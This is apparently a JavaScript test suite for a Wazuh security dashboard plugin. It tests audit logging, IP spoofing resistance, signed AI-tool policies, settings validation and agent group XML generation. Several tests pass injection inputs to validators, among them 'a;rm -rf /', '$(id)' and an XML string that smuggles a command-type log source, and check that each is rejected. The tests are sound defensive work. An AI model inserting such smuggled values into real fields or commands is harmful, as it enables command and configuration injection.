  assert.equal(c('POST', '/api/request', {}, { method: 'PUT', path: '/agents/003/restart' })[0], 'thay_doi');
  for (const [m, p] of [['PUT', '/manager/configuration'], ['PUT', '/security/users/1'], ['DELETE', '/agents?agents_list=003'], ['PUT', '/rules/files/local_rules.xml']])
    assert.equal(c('POST', '/api/request', {}, { method: m, path: p })[0], 'bao_mat', m + ' ' + p);
  // Dev Tools: đọc = xem, ghi / xoá = nhạy cảm
  assert.deepEqual(c('POST', '/api/console/proxy', { method: 'GET', path: '_cat/indices' }), ['xem', 'Dev Tools: truy vấn trực tiếp kho dữ liệu', 'GET _cat/indices']);
  assert.equal(c('POST', '/api/console/proxy', { method: 'DELETE', path: 'wazuh-alerts-*' })[0], 'bao_mat');
  assert.equal(c('PUT', '/api/v1/configuration/internalusers/ketoan')[0], 'bao_mat');
  assert.equal(c('GET', '/api/v1/configuration/internalusers')[0], 'xem');
  assert.deepEqual(c('GET', '/app/wz-home'), ['xem', 'Mở trang', 'wz-home']);
  assert.equal(c('POST', '/auth/login')[0], 'dang_nhap');
  // lệnh nền của Wazuh gốc gửi bằng POST nhưng chỉ đọc → xem (đo trên hệ thống thật: /api/ism/accountInfo mỗi lần mở trang)
  for (const [m, p] of [['POST', '/api/ism/accountInfo'], ['POST', '/api/login'], ['POST', '/api/check-stored-api'], ['GET', '/elastic/security/current-platform'], ['GET', '/hosts/apis']])
    assert.equal(c(m, p)[0], 'xem', m + ' ' + p);
  assert.equal(c('PUT', '/api/saved_objects/index-pattern/wazuh-alerts-*')[0], 'thay_doi');
  // IP: sau proxy nội bộ (Traefik) lấy địa chỉ proxy gắn cuối X-Forwarded-For; kết nối thẳng từ Internet: KHÔNG tin header (giả mạo được)
  assert.equal(clientIp({ 'x-forwarded-for': '1.2.3.4, 203.0.113.9' }, '::ffff:172.18.0.3'), '203.0.113.9');
  assert.equal(clientIp({ 'x-forwarded-for': '10.0.0.1' }, '198.51.100.7'), '198.51.100.7');
});

test('nhật ký hoạt động: gộp lượt xem lặp lại, ghi ngay thay đổi / lỗi, xoay vòng theo ngày không mất dòng, không ghi được tệp thì vẫn để lại dấu vết', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'vce-au-'));
  let t = new Date('2026-12-13T23:59:58Z');
  const a = makeAudit({ dir, now: () => t, windowMs: 1e9 });
  const base = { user: 'admin', admin: true, roles: ['all_access'], ip: '203.0.113.7', query: {}, ms: 3 };
  for (let i = 0; i < 5; i++) a.record(Object.assign({ method: 'GET', pathname: '/api/vncybereye/overview', status: 200 }, base));
  a.record(Object.assign({ method: 'POST', pathname: '/api/vncybereye/rules/file', status: 200, note: { target: 'local_rules.xml', detail: 'sửa nội dung (10 byte)' } }, base));
  a.record(Object.assign({ method: 'GET', pathname: '/api/vncybereye/audit', status: 403 }, base, { user: 'viewer', admin: false }));
  let rows = readAudit(dir);
  assert.deepEqual(rows.map(r => [r.user, r.kind, r.result]), [['admin', 'bao_mat', 'thanh_cong'], ['viewer', 'xem', 'bi_tu_choi']], 'thay đổi và từ chối ghi ngay; lượt xem chờ gộp');
  assert.equal(rows[0].target, 'local_rules.xml');
  a.flush();
  rows = readAudit(dir);
  assert.deepEqual([rows[2].action, rows[2].count], ['Xem Tổng quan', 5]);
  // sang ngày mới (UTC): tệp cũ đổi tên audit-<ngày cũ>.json, dòng mới vào audit.json mới
  t = new Date('2026-12-14T00:00:01Z');
  a.record(Object.assign({ method: 'POST', pathname: '/auth/login', status: 401 }, base, { user: 'ketoan' }));
  assert.equal(readAudit(dir, 'audit-2026-12-13.json').length, 3);
  assert.deepEqual(readAudit(dir).map(r => [r.user, r.action, r.result]), [['ketoan', 'Đăng nhập thất bại', 'chua_dang_nhap']]);
  a.stop();
  assert.equal((fs.statSync(path.join(dir, 'audit.json')).mode & 0o777).toString(8), '640');
  // dashboard tắt qua đêm: lúc mở lại, tệp còn của hôm trước được xoay vòng trước khi ghi
  fs.utimesSync(path.join(dir, 'audit.json'), new Date('2026-12-14T10:00:00Z'), new Date('2026-12-14T10:00:00Z'));
  t = new Date('2026-12-15T08:00:00Z');
  const b = makeAudit({ dir, now: () => t, windowMs: 1e9 });
  b.record(Object.assign({ method: 'POST', pathname: '/api/vncybereye/triage', status: 200 }, base)); b.stop();
  assert.equal(readAudit(dir, 'audit-2026-12-14.json').length, 1);
  assert.equal(readAudit(dir).length, 1);
  // không ghi được (thư mục là một tệp) → báo lỗi MỘT lần, mỗi sự kiện vẫn in ra nhật ký dashboard
  const logs = [], errs = [];
  const bad = makeAudit({ dir: path.join(dir, 'audit.json', 'x'), now: () => t, windowMs: 1e9, log: { log: (...x) => logs.push(x.join(' ')), error: (...x) => errs.push(x.join(' ')) } });
  bad.record(Object.assign({ method: 'POST', pathname: '/api/vncybereye/triage', status: 200 }, base));
  bad.record(Object.assign({ method: 'POST', pathname: '/api/vncybereye/group', status: 200 }, base));
  bad.stop();
  assert.equal(errs.length, 1); assert.equal(logs.length, 2); assert.match(logs[1], /AUDIT-EVENT .*Thay đổi nhóm máy/);
});

test('nhật ký hoạt động: móc onPreResponse ghi MỌI yêu cầu (cả trang Wazuh gốc); đăng nhập lấy tên tài khoản, KHÔNG BAO GIỜ mật khẩu', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'vce-hook-'));
  process.env.VCE_AUDIT_DIR = dir;
  const routes = M.loadPlugin();
  const { preResponse, preRouting } = routes.hooks;
  assert.equal(typeof preResponse, 'function'); assert.equal(typeof preRouting, 'function');
  const t = { next: () => 'next' };
  const RAW = Symbol('request');
  const rq = (id, method, url, extra = {}) => Object.assign({ id, route: { method: method.toLowerCase() }, url: new URL(url, 'http://x'), headers: { 'x-forwarded-for': '203.0.113.50' },
    socket: { socket: { remoteAddress: '::ffff:172.18.0.9' } } }, extra);
  const login = rq('1', 'POST', '/auth/login', { [RAW]: { payload: { username: 'ketoan', password: 'Bi-Mat-123!' } } });
  assert.equal(await preRouting(login, {}, t), 'next');
  assert.equal(await preResponse(login, { statusCode: 401 }, t), 'next');
  const wzReq = rq('2', 'POST', '/api/request', { __auth: ADMIN, [RAW]: { payload: { method: 'DELETE', path: '/agents?agents_list=007', body: { secret: 'không ghi' } } } });
  await preResponse(wzReq, { statusCode: 200 }, t);
  await preResponse(rq('3', 'GET', '/4141102807/bundles/core/core.entry.js', { __auth: ADMIN }), { statusCode: 200 }, t);
  routes.plugin.stop();
  const text = fs.readFileSync(path.join(dir, 'audit.json'), 'utf8');
  assert.doesNotMatch(text, /Bi-Mat-123|password|không ghi|secret/);
  const rows = readAudit(dir);
  assert.deepEqual(rows.map(r => [r.user, r.kind, r.action, r.target, r.result, r.ip]), [
    ['ketoan', 'dang_nhap', 'Đăng nhập thất bại', '', 'chua_dang_nhap', '203.0.113.50'],
    ['admin', 'bao_mat', 'Thay đổi qua Wazuh API (trang Wazuh gốc)', 'DELETE /agents?agents_list=007', 'thanh_cong', '203.0.113.50']]);
  assert.equal(rows[1].admin, true);
});

test('nhật ký hoạt động: chỉ quản trị viên đọc; truy vấn cố định nhóm vncybereye_audit; hàng đợi cảnh báo bỏ nhật ký mức thấp (vẫn lọc được theo nhóm)', async () => {
  const v = setup(VIEWER);
  const r = await v.call('GET', '/api/vncybereye/audit');
  assert.equal(r.status, 403); assert.ok(!v.idxLog.some(x => x.p.includes('_search')), 'người xem: không truy vấn gì');
  const a = setup(ADMIN, { indexer: async () => ({ status: 200, body: { hits: { total: { value: 1 }, hits: [{ _id: 'x1', sort: [1, 'x1'],
    _source: { timestamp: '2026-12-13T10:00:00Z', rule: { id: '100606', level: 9 }, data: { vce_audit: { user: 'admin', action: 'Sửa tệp quy tắc phát hiện', kind: 'bao_mat', result: 'thanh_cong' } } } }] },
    aggregations: { time: { buckets: [{ key: 1, k: { buckets: [{ key: 'bao_mat', doc_count: 1 }] } }] }, users: { buckets: [{ key: 'admin', doc_count: 1, bad: { doc_count: 0 } }] },
      ips: { buckets: [] }, actions: { buckets: [] }, res: { buckets: [{ key: 'thanh_cong', doc_count: 1 }] }, kind: { buckets: [{ key: 'bao_mat', doc_count: 1 }] }, loginFail: { doc_count: 0 } } } }) });
  const ok = await a.call('GET', '/api/vncybereye/audit?user=viewer&kind=bao_mat&result=xxx&q=' + encodeURIComponent('quy tắc'));
  assert.equal(ok.status, 200);
  assert.deepEqual(ok.body.stats.time, [[1, [0, 0, 1, 0]]]);
  assert.deepEqual([ok.body.items[0].user, ok.body.items[0].level], ['admin', 9]);
  const q = a.idxLog.find(x => x.p === '/wazuh-alerts-4.x-*/_search').body.query.bool;
  assert.deepEqual(q.filter.slice(1), [{ term: { 'rule.groups': 'vncybereye_audit' } }, { term: { 'data.vce_audit.user': 'viewer' } }, { term: { 'data.vce_audit.kind': 'bao_mat' } }],
    'kết quả không thuộc danh sách cho phép → bỏ qua');
  const low = { bool: { filter: [{ term: { 'rule.groups': 'vncybereye_audit' } }, { range: { 'rule.level': { lt: 7 } } }] } };
  await a.call('GET', '/api/vncybereye/alerts');
  assert.deepEqual(a.idxLog.filter(x => x.p === '/wazuh-alerts-4.x-*/_search').pop().body.query.bool.must_not, [low]);
  await a.call('GET', '/api/vncybereye/alerts?group=vncybereye_audit');
  assert.deepEqual(a.idxLog.filter(x => x.p === '/wazuh-alerts-4.x-*/_search').pop().body.query.bool.must_not, []);
  await a.call('GET', '/api/vncybereye/overview');
  assert.deepEqual(a.idxLog.filter(x => x.p === '/wazuh-alerts-4.x-*/_search').pop().body.query.bool.must_not, [low]);
});

// ---------- Chính sách AI ----------
const crypto = require('node:crypto');
const AIP = require('../../vncybereye/server/aipolicy.js');
const { makeAiPolicy, cmpVersion } = AIP;
function aiKeys() {
  const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
  const pub = publicKey.export({ format: 'der', type: 'spki' }).subarray(12).toString('base64');
  return { pub, sign: (buf) => crypto.sign(null, buf, privateKey).toString('base64') };
}
const POL = (v, mode = 'audit', extra = '') => Buffer.from(`version: "${v}"\nmode: ${mode}\nallowed: [ollama]\ndenied: [claude-code]\nprofiles:\n  - name: dev\n    hosts: ['^DEV-']\n    mode: strict\n    allow: [codex-cli]\n${extra}`);

test('chính sách AI: chỉ nhận bản có chữ ký Ed25519 của đơn vị; tương thích chữ ký do "cybereye-aiguard sign" (Go) tạo', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'vce-aip-'));
  const k = aiKeys(), aip = makeAiPolicy({ dir, pubKey: k.pub });
  const raw = POL('2026.12.13-1');
  const empty = aip.read();
  assert.equal(empty.exists, false);
  assert.deepEqual(aip.check(raw, k.sign(raw), empty, false).ok, true);
  // nội dung bị sửa sau khi ký / ký bằng khoá khác / chữ ký hỏng → từ chối
  assert.match(aip.check(Buffer.concat([raw, Buffer.from('#')]), k.sign(raw), empty).error, /không khớp/);
  assert.match(aip.check(raw, aiKeys().sign(raw), empty).error, /không khớp/);
  assert.match(aip.check(raw, 'abc', empty).error, /sai định dạng/);
  // chữ ký hợp lệ nhưng nội dung không hợp lệ (chế độ lạ) → từ chối, không ghi
  const bad = POL('2026.12.13-2', 'tat-het');
  assert.match(aip.check(bad, k.sign(bad), empty).error, /"mode" phải là/);
  // chưa có / sai khoá công khai → 503, không nhận gì
  assert.equal(makeAiPolicy({ dir, pubKey: '' }).check(raw, k.sign(raw), empty).status, 503);
  assert.equal(makeAiPolicy({ dir, pubKey: 'bm90LWEta2V5' }).key.error, 'khoa_sai');
  // ghi: đúng các byte đã ký, quyền 0644, không để lại tệp tạm ở thư mục nhóm (Wazuh đồng bộ mọi tệp ở đó)
  aip.write(raw, k.sign(raw));
  assert.deepEqual(fs.readdirSync(dir).filter(f => !f.startsWith('.')).sort(), ['aiguard-policy.yml', 'aiguard-policy.yml.sig']);
  assert.deepEqual(fs.readdirSync(path.join(dir, '.vce-tmp')), []);
  assert.ok(fs.readFileSync(path.join(dir, 'aiguard-policy.yml')).equals(raw));
  assert.equal((fs.statSync(path.join(dir, 'aiguard-policy.yml')).mode & 0o777).toString(8), '644');
  const cur = aip.read();
  assert.deepEqual([cur.signature, cur.summary.version, cur.summary.mode, cur.summary.profiles[0].mode, cur.sha256], ['hop_le', '2026.12.13-1', 'audit', 'strict', crypto.createHash('sha256').update(raw).digest('hex')]);
  // dùng lại đúng bản đang chạy / bản cũ hơn → 409 (chống dùng lại bản cũ đã ký); bản cũ chỉ áp khi chủ động xác nhận
  assert.equal(aip.check(raw, k.sign(raw), cur).status, 409);
  const old = POL('2026.12.06-1', 'audit', '# cũ\n');
  assert.deepEqual([aip.check(old, k.sign(old), cur).status, aip.check(old, k.sign(old), cur).older], [409, true]);
  assert.equal(aip.check(old, k.sign(old), cur, true).ok, true);
  assert.deepEqual([cmpVersion('2026.12.13-10', '2026.12.13-9'), cmpVersion('2026.12.06-1', '2026.12.13-1'), cmpVersion('1.2', '1.2')], [1, -1, 0]);
  // chữ ký của chính công cụ Go (cybereye-aiguard sign) qua được: kiểm bằng khoá công khai sinh từ cùng seed
  const seed = crypto.randomBytes(32);
  const priv = crypto.createPrivateKey({ key: Buffer.concat([Buffer.from('302e020100300506032b657004220420', 'hex'), seed]), format: 'der', type: 'pkcs8' });
  const pubB64 = crypto.createPublicKey(priv).export({ format: 'der', type: 'spki' }).subarray(12).toString('base64');
  const go = makeAiPolicy({ dir: fs.mkdtempSync(path.join(os.tmpdir(), 'vce-aip-')), pubKey: pubB64 });
  assert.equal(go.verify(raw, crypto.sign(null, raw, priv).toString('base64') + '\n'), 'hop_le');
});

test('chính sách AI: xem được với mọi tài khoản; áp dụng CHỈ quản trị viên, lưu lịch sử (kèm chữ ký) TRƯỚC khi ghi, không lưu được lịch sử thì không ghi', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'vce-aip-'));
  const k = aiKeys();
  process.env.VCE_AIGUARD_DIR = dir; process.env.AIGUARD_PUBKEY = k.pub;
  const raw = POL('2026.12.13-1'), body = { policy: raw.toString('base64'), sig: k.sign(raw) };
  const docs = [];
  const indexer = (fail) => async (m, p, b) => {
    if (p === '/vncybereye-cau-hinh') return { status: 200, body: {} };
    if (p.startsWith('/vncybereye-cau-hinh/_doc')) { if (fail) return { status: 500, body: {} }; docs.push(b); return { status: 201, body: {} }; }
    return { status: 200, body: { hits: { total: { value: 0 }, hits: [] }, aggregations: { a: { buckets: [{ key: 'KT-PC07', last: { hits: { hits: [{ _source: { timestamp: '2026-12-13T10:00:00Z',
      data: { aiguard: { event_type: 'agent_health', policy_version: '2026.12.13-1', mode: 'restricted', profile: 'ke-toan', health: { policy_hash: crypto.createHash('sha256').update(raw).digest('hex'), policy_verified: true } } } } }] } } }] } } } };
  };
  const wazuh = async (method, p) => (p.startsWith('/groups/ai-guard/agents') ? { status: 200, data: { data: { affected_items: [{ id: '007', name: 'KT-PC07', status: 'active', os: { name: 'Windows 11' } }] } } } : { status: 200, data: { data: { affected_items: [] } } });
  const v = setup(VIEWER, { indexer: indexer(false), wazuh });
  assert.equal((await v.call('POST', '/api/vncybereye/ai-policy', { body })).status, 403);
  assert.deepEqual(fs.readdirSync(dir), [], 'người xem: không ghi gì');
  const r0 = await v.call('GET', '/api/vncybereye/ai-policy');
  assert.deepEqual([r0.status, r0.body.exists, r0.body.admin, r0.body.key.error], [200, false, false, undefined]);
  // không lưu được lịch sử → không áp dụng
  const f = setup(ADMIN, { indexer: indexer(true), wazuh });
  const rf = await f.call('POST', '/api/vncybereye/ai-policy', { body });
  assert.equal(rf.status, 502); assert.deepEqual(fs.readdirSync(dir), []);
  const a = setup(ADMIN, { indexer: indexer(false), wazuh });
  const bad = await a.call('POST', '/api/vncybereye/ai-policy', { body: { policy: body.policy, sig: aiKeys().sign(raw) } });
  assert.equal(bad.status, 400); assert.deepEqual(fs.readdirSync(dir), []); assert.equal(docs.length, 0, 'bị từ chối thì không ghi lịch sử');
  const ok = await a.call('POST', '/api/vncybereye/ai-policy', { body });
  assert.deepEqual([ok.status, ok.body.version], [200, '2026.12.13-1']);
  assert.deepEqual([docs[0].kind, docs[0].name, docs[0].version, docs[0].sig_after, docs[0].b64_after], ['ai-policy', 'ai-guard', '2026.12.13-1', body.sig, body.policy]);
  const g = await a.call('GET', '/api/vncybereye/ai-policy');
  assert.deepEqual([g.body.signature, g.body.summary.denied, g.body.agents[0].guard.version, g.body.agents[0].guard.hash === g.body.sha256], ['hop_le', ['claude-code'], '2026.12.13-1', true]);
  assert.equal(g.body.raw, undefined, 'không trả Buffer thô');
  delete process.env.VCE_AIGUARD_DIR; delete process.env.AIGUARD_PUBKEY;
});

// ---------- Cài đặt chung ----------
function settingsIndexer() {
  const st = { doc: null, seq: 0, logs: [], failLog: false };
  const fn = async (m, p, b) => {
    if (p === '/vncybereye-cau-hinh' || p === '/vncybereye-cai-dat') return { status: 200, body: {} };
    if (p.startsWith('/vncybereye-cau-hinh/_doc')) { if (st.failLog) return { status: 500, body: {} }; st.logs.push(b); return { status: 201, body: {} }; }
    if (m === 'POST' && p === '/vncybereye-cai-dat*/_search') { assert.deepEqual(b.query, { ids: { values: ['chung'] } }); assert.equal(b.seq_no_primary_term, true);
      return { status: 200, body: { hits: { hits: st.doc ? [{ _index: 'vncybereye-cai-dat', _id: 'chung', _seq_no: st.seq, _primary_term: 1, _source: st.doc }] : [] } } }; }
    if (m === 'PUT' && p.startsWith('/vncybereye-cai-dat/_doc/chung?')) {
      const q = new URLSearchParams(p.split('?')[1]);
      if (q.get('op_type') === 'create' ? st.doc : +q.get('if_seq_no') !== st.seq) return { status: 409, body: {} };
      st.doc = b; st.seq++; return { status: st.seq === 1 ? 201 : 200, body: {} };
    }
    return { status: 200, body: { hits: { total: { value: 0 }, hits: [] }, aggregations: {} } };
  };
  return { st, fn };
}

test('cài đặt chung: mọi người đọc; CHỈ quản trị viên ghi; kiểm từng giá trị; khoá lạc quan; lịch sử trước khi ghi; áp vào trang Thêm máy', async () => {
  const x = settingsIndexer();
  const v = setup(VIEWER, { indexer: x.fn });
  const g0 = await v.call('GET', '/api/vncybereye/settings');
  assert.deepEqual([g0.status, g0.body.values.alert_min, g0.body.values.refresh_sec, g0.body.seq, g0.body.admin], [200, 7, 30, null, false]);
  assert.equal((await v.call('POST', '/api/vncybereye/settings', { body: { seq: null, values: { alert_min: 0 } } })).status, 403);
  const a = setup(ADMIN, { indexer: x.fn });
  const bad = async (values) => (await a.call('POST', '/api/vncybereye/settings', { body: { seq: null, values } })).status;
  for (const m of ['127.0.0.1', 'localhost', '::1', '0.0.0.0', 'a;rm -rf /', 'x y', '-bad.example', '$(id)'])
    assert.equal(await bad({ manager_addr: m }), 400, m);
  for (const values of [{ alert_min: 5 }, { refresh_sec: 1 }, { default_hours: 13 }, { notice_kind: 'html' }, { notice: 'a\u0007b' }])
    assert.equal(await bad(values), 400, JSON.stringify(values));
  assert.equal((await a.call('POST', '/api/vncybereye/settings', { body: { seq: null, values: { evil: 1 } } })).status, 400, 'khoá lạ bị chặn ở schema');
  assert.equal(x.st.doc, null, 'giá trị sai: không ghi gì');
  // không lưu được lịch sử → không ghi
  x.st.failLog = true;
  assert.equal((await a.call('POST', '/api/vncybereye/settings', { body: { seq: null, values: { manager_addr: 'soc.congty.vn' } } })).status, 502);
  assert.equal(x.st.doc, null); x.st.failLog = false;
  const ok = await a.call('POST', '/api/vncybereye/settings', { body: { seq: null, values: { manager_addr: 'soc.congty.vn', alert_min: 10, notice: 'Bảo trì 22:00 <b>tối nay</b>' } } });
  assert.deepEqual([ok.status, ok.body.changed], [200, ['manager_addr', 'alert_min', 'notice']]);
  assert.deepEqual([x.st.doc.updated_by, x.st.doc.manager_addr, x.st.doc.refresh_sec], ['admin', 'soc.congty.vn', 30]);
  assert.equal(JSON.parse(x.st.logs[0].before).manager_addr, ''); assert.equal(JSON.parse(x.st.logs[0].after).alert_min, 10);
  // bản đã cũ (người khác vừa lưu) → 409, không đè
  const stale = await a.call('POST', '/api/vncybereye/settings', { body: { seq: null, values: { alert_min: 0 } } });
  assert.equal(stale.status, 409); assert.equal(x.st.doc.alert_min, 10);
  const g1 = await v.call('GET', '/api/vncybereye/settings');
  assert.equal(g1.body.seq, '1:1');
  assert.equal((await a.call('POST', '/api/vncybereye/settings', { body: { seq: g1.body.seq, values: { refresh_sec: 60 } } })).status, 200);
  // áp cho mọi người: trang Thêm máy dùng địa chỉ đã đặt; /me mang cài đặt về trình duyệt
  const e = await v.call('GET', '/api/vncybereye/enroll', { headers: { host: 'localhost:5601' } });
  assert.deepEqual([e.body.manager, e.body.from], ['soc.congty.vn', 'cai-dat']);
  const me = await v.call('GET', '/api/vncybereye/me');
  assert.deepEqual([me.body.settings.alert_min, me.body.settings.refresh_sec, me.body.settings.notice], [10, 60, 'Bảo trì 22:00 <b>tối nay</b>']);
  // giá trị hỏng trong kho (sửa tay qua Dev Tools) → dùng mặc định, không truyền ra trình duyệt
  x.st.doc.manager_addr = 'a;b'; x.st.doc.refresh_sec = 1;
  const me2 = await v.call('GET', '/api/vncybereye/me');
  assert.deepEqual([me2.body.settings.manager_addr, me2.body.settings.refresh_sec], ['', 30]);
});

test('nhóm máy: đưa / gỡ NHIỀU máy một lần (luôn kèm group_id); máy đã có trong nhóm không tính là lỗi; báo máy nào không làm được', async () => {
  const v = setup(VIEWER, { wazuh: cfgWazuh() });
  assert.equal((await v.call('POST', '/api/vncybereye/group', { body: { name: 'web', agents: ['005'], member: true } })).status, 403);
  const a = setup(ADMIN, { wazuh: cfgWazuh() });
  for (const agents of [[], ['000'], ['5;x'], ['005', 'abc']])
    assert.equal((await a.call('POST', '/api/vncybereye/group', { body: { name: 'web', agents, member: true } })).status, 400, JSON.stringify(agents));
  assert.equal((await a.call('POST', '/api/vncybereye/group', { body: { name: 'default', agents: ['005'], member: false } })).status, 400, 'không gỡ khỏi default');
  assert.equal(a.calls.wz.length, 0);
  const r = await a.call('POST', '/api/vncybereye/group', { body: { name: 'web', agents: ['005', '003', '009', '005'], member: true } });
  assert.equal(r.status, 200);
  assert.deepEqual([r.body.done, r.body.already, r.body.failed.map(x => x.id), r.body.ok], [['005'], ['003'], ['009'], false]);
  const put = a.calls.wz.find(c => c.method === 'PUT');
  assert.deepEqual([put.path, put.params], ['/agents/group', { group_id: 'web', agents_list: '005,003,009' }], 'một lệnh, bỏ trùng');
  const del = await a.call('POST', '/api/vncybereye/group', { body: { name: 'web', agents: ['005'], member: false } });
  assert.deepEqual([del.status, del.body.done], [200, ['005']]);
  assert.equal(a.calls.wz.find(c => c.method === 'DELETE').params.group_id, 'web');
});

test('cấu hình nhóm bằng biểu mẫu: máy chủ tự sinh XML từ giá trị đã kiểm; chặn chèn XML, đường dẫn tương đối, định dạng / kênh lạ', async () => {
  const GF = require('../../vncybereye/server/groupform');
  const a = setup(ADMIN, { wazuh: cfgWazuh(), indexer: async () => ({ status: 201, body: {} }) });
  const post = (form, name = 'web') => a.call('POST', '/api/vncybereye/group', { body: { name, form } });
  for (const form of [{ dirs: [{ path: '/x</directories><localfile><log_format>command</log_format><location>id</location></localfile>' }] },
    { dirs: [{ path: 'var/www' }] }, { dirs: [{ path: '/var/*' }] }, { logs: [{ path: '/var/log/a', format: 'command' }] }, { logs: [{ path: '/var/log/a', format: 'full_command' }] },
    { logs: [{ path: '/a"b', format: 'syslog' }] }, { channels: ['Security'] }, { freq_h: 2 }, { dirs: Array.from({ length: 51 }, (_, i) => ({ path: '/d' + i })) }])
    assert.equal((await post(form)).status, 400, JSON.stringify(form).slice(0, 80));
  assert.equal((await post({ dirs: [] }, 'default')).status, 400, 'default vẫn chỉ sửa trong mã nguồn');
  assert.ok(!a.calls.wz.some(c => c.method === 'PUT'), 'giá trị sai: không gửi gì tới Wazuh');
  const ok = await post({ freq_h: 6, dirs: [{ path: '/var/www', realtime: true, changes: true }, { path: 'C:\\inetpub', whodata: true }],
    logs: [{ path: '/var/log/nginx/*.log', format: 'apache' }], channels: ['Microsoft-Windows-Sysmon/Operational'] });
  assert.equal(ok.status, 200);
  const xml = a.calls.wz.find(c => c.method === 'PUT').body;
  assert.match(xml, /<agent_config>\n  <syscheck>\n    <frequency>21600<\/frequency>\n    <directories check_all="yes" realtime="yes" report_changes="yes">\/var\/www<\/directories>/);
  assert.match(xml, /<agent_config os="Windows">[\s\S]*whodata="yes">C:\\inetpub<[\s\S]*<log_format>eventchannel<\/log_format>\n    <location>Microsoft-Windows-Sysmon\/Operational</);
  assert.ok(!/<agent_config>[^]*C:\\inetpub[^]*<\/agent_config>\n\n<agent_config os/.test(xml), 'đường dẫn Windows chỉ trong khối os="Windows"');
  assert.equal(GF.toXml(GF.check({}).form).includes('<syscheck>'), false, 'biểu mẫu trống: không khai báo gì thêm');
  const g = await a.call('GET', '/api/vncybereye/group?name=web');
  assert.ok(g.body.options && g.body.options.formats.apache && !g.body.options.formats.command, 'trình duyệt nhận danh sách cho phép từ máy chủ');
});

test('chính sách AI bằng biểu mẫu: máy chủ dựng bản để ký (không ghi), trình duyệt ký, áp dụng qua đường kiểm chữ ký cũ; chặn ghi đè; giữ phần kỹ thuật', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'vce-aip-'));
  const k = aiKeys();
  const tpl = path.join(__dirname, '../../ai-guard/policy/aiguard-policy.yml');
  process.env.VCE_AIGUARD_DIR = dir; process.env.AIGUARD_PUBKEY = k.pub; process.env.VCE_AIGUARD_TEMPLATE = tpl;
  const indexer = async (m, p) => (p === '/vncybereye-cau-hinh' ? { status: 200, body: {} } : p.startsWith('/vncybereye-cau-hinh') ? { status: 201, body: {} } : { status: 200, body: { hits: { total: { value: 0 }, hits: [] }, aggregations: { a: { buckets: [] } } } });
  const wazuh = async () => ({ status: 200, data: { data: { affected_items: [] } } });
  try {
    const v = setup(VIEWER, { indexer, wazuh });
    const g = await v.call('GET', '/api/vncybereye/ai-policy');
    // nhóm chưa có chính sách → biểu mẫu bắt đầu từ bản mẫu trong mã nguồn; khoá công khai trả về để trình duyệt tự kiểm khoá bí mật
    assert.deepEqual([g.body.exists, g.body.editor.ok, g.body.editor.from, g.body.pub], [false, true, 'mau', k.pub]);
    assert.ok(g.body.editor.catalog.length >= 20 && g.body.editor.catalog.some(x => x.id === 'claude-code'));
    const form = g.body.editor.form;
    assert.equal((await v.call('POST', '/api/vncybereye/ai-policy/draft', { body: { form } })).status, 403);
    const a = setup(ADMIN, { indexer, wazuh });
    assert.equal((await a.call('POST', '/api/vncybereye/ai-policy/draft', { body: { form } })).status, 400, 'chưa đổi gì');
    for (const f of [{ ...form, mode: 'off' }, { ...form, tools: { 'rm -rf': 'allow' } }, { ...form, profiles: [{ name: 'x', hosts: ['.*'] }] }, { ...form, profiles: [{ name: 'X Y', hosts: ['A'] }] }])
      assert.equal((await a.call('POST', '/api/vncybereye/ai-policy/draft', { body: { form: f } })).status, 400, JSON.stringify(f).slice(0, 60));
    const f1 = JSON.parse(JSON.stringify(form)); f1.mode = 'restricted'; f1.tools['claude-desktop'] = 'deny';
    f1.profiles.push({ name: 'ke-toan-moi', hosts: ['KT-PC07'], mode: 'strict', allow: [], deny: [] });
    const dr = await a.call('POST', '/api/vncybereye/ai-policy/draft', { body: { form: f1 } });
    assert.equal(dr.status, 200);
    assert.ok(!fs.existsSync(path.join(dir, 'aiguard-policy.yml')), 'soạn bản: không ghi gì');
    // KT-PC07 đã khớp hồ sơ ke-toan-hanh-chinh (KT-*) đứng trước → cảnh báo hồ sơ mới không có tác dụng với máy đó
    assert.equal(dr.body.warnings.length, 1); assert.match(dr.body.warnings[0], /ke-toan-moi: KT-PC07 đã khớp hồ sơ ke-toan-hanh-chinh/);
    assert.ok(dr.body.changes.every(c => !/^Sửa hồ sơ [^:]+$/.test(c)), 'sửa hồ sơ phải nói rõ sửa gì');
    assert.ok(dr.body.changes.includes('Chế độ chung: Chỉ giám sát → Hạn chế') && dr.body.changes.some(c => /Claude Desktop: theo chế độ → bị cấm/.test(c)), dr.body.changes.join('|'));
    const raw = Buffer.from(dr.body.policy, 'base64'), txt = raw.toString();
    assert.match(txt, /^# Chính sách AI/); assert.match(txt, /\n {4}hosts:\n {6}- \^KT-PC07\$/);
    assert.match(txt, /signatures:/); assert.match(txt, /heartbeat_seconds: 3600/, 'phần kỹ thuật giữ nguyên');
    // ký bằng khoá KHÁC → máy chủ từ chối; đúng khoá → áp dụng
    assert.equal((await a.call('POST', '/api/vncybereye/ai-policy', { body: { policy: dr.body.policy, sig: aiKeys().sign(raw), base: dr.body.base } })).status, 400);
    const ok = await a.call('POST', '/api/vncybereye/ai-policy', { body: { policy: dr.body.policy, sig: k.sign(raw), base: dr.body.base } });
    assert.deepEqual([ok.status, ok.body.version], [200, dr.body.version]);
    assert.equal(fs.readFileSync(path.join(dir, 'aiguard-policy.yml'), 'utf8'), txt, 'ghi đúng các byte đã ký');
    // bản soạn trên nền cũ (base = null) sau khi đã có bản mới → 409, không đè
    const stale = await a.call('POST', '/api/vncybereye/ai-policy', { body: { policy: dr.body.policy, sig: k.sign(raw), base: null } });
    assert.equal(stale.status, 409); assert.match(stale.body.message, /người khác thay đổi/);
    // lần sửa sau: gốc là bản đang áp dụng, phiên bản tăng
    const g2 = await a.call('GET', '/api/vncybereye/ai-policy');
    assert.deepEqual([g2.body.editor.from, g2.body.editor.form.mode, g2.body.editor.form.profiles.slice(-1)[0].hosts], ['dang-ap-dung', 'restricted', ['KT-PC07']]);
    const f2 = g2.body.editor.form; f2.data.paths.push('D:/HoSoMoi');
    const d2 = await a.call('POST', '/api/vncybereye/ai-policy/draft', { body: { form: f2 } });
    assert.equal(AIP.cmpVersion(d2.body.version, dr.body.version), 1); assert.equal(d2.body.base, ok.body.sha256);
  } finally { delete process.env.VCE_AIGUARD_TEMPLATE; }
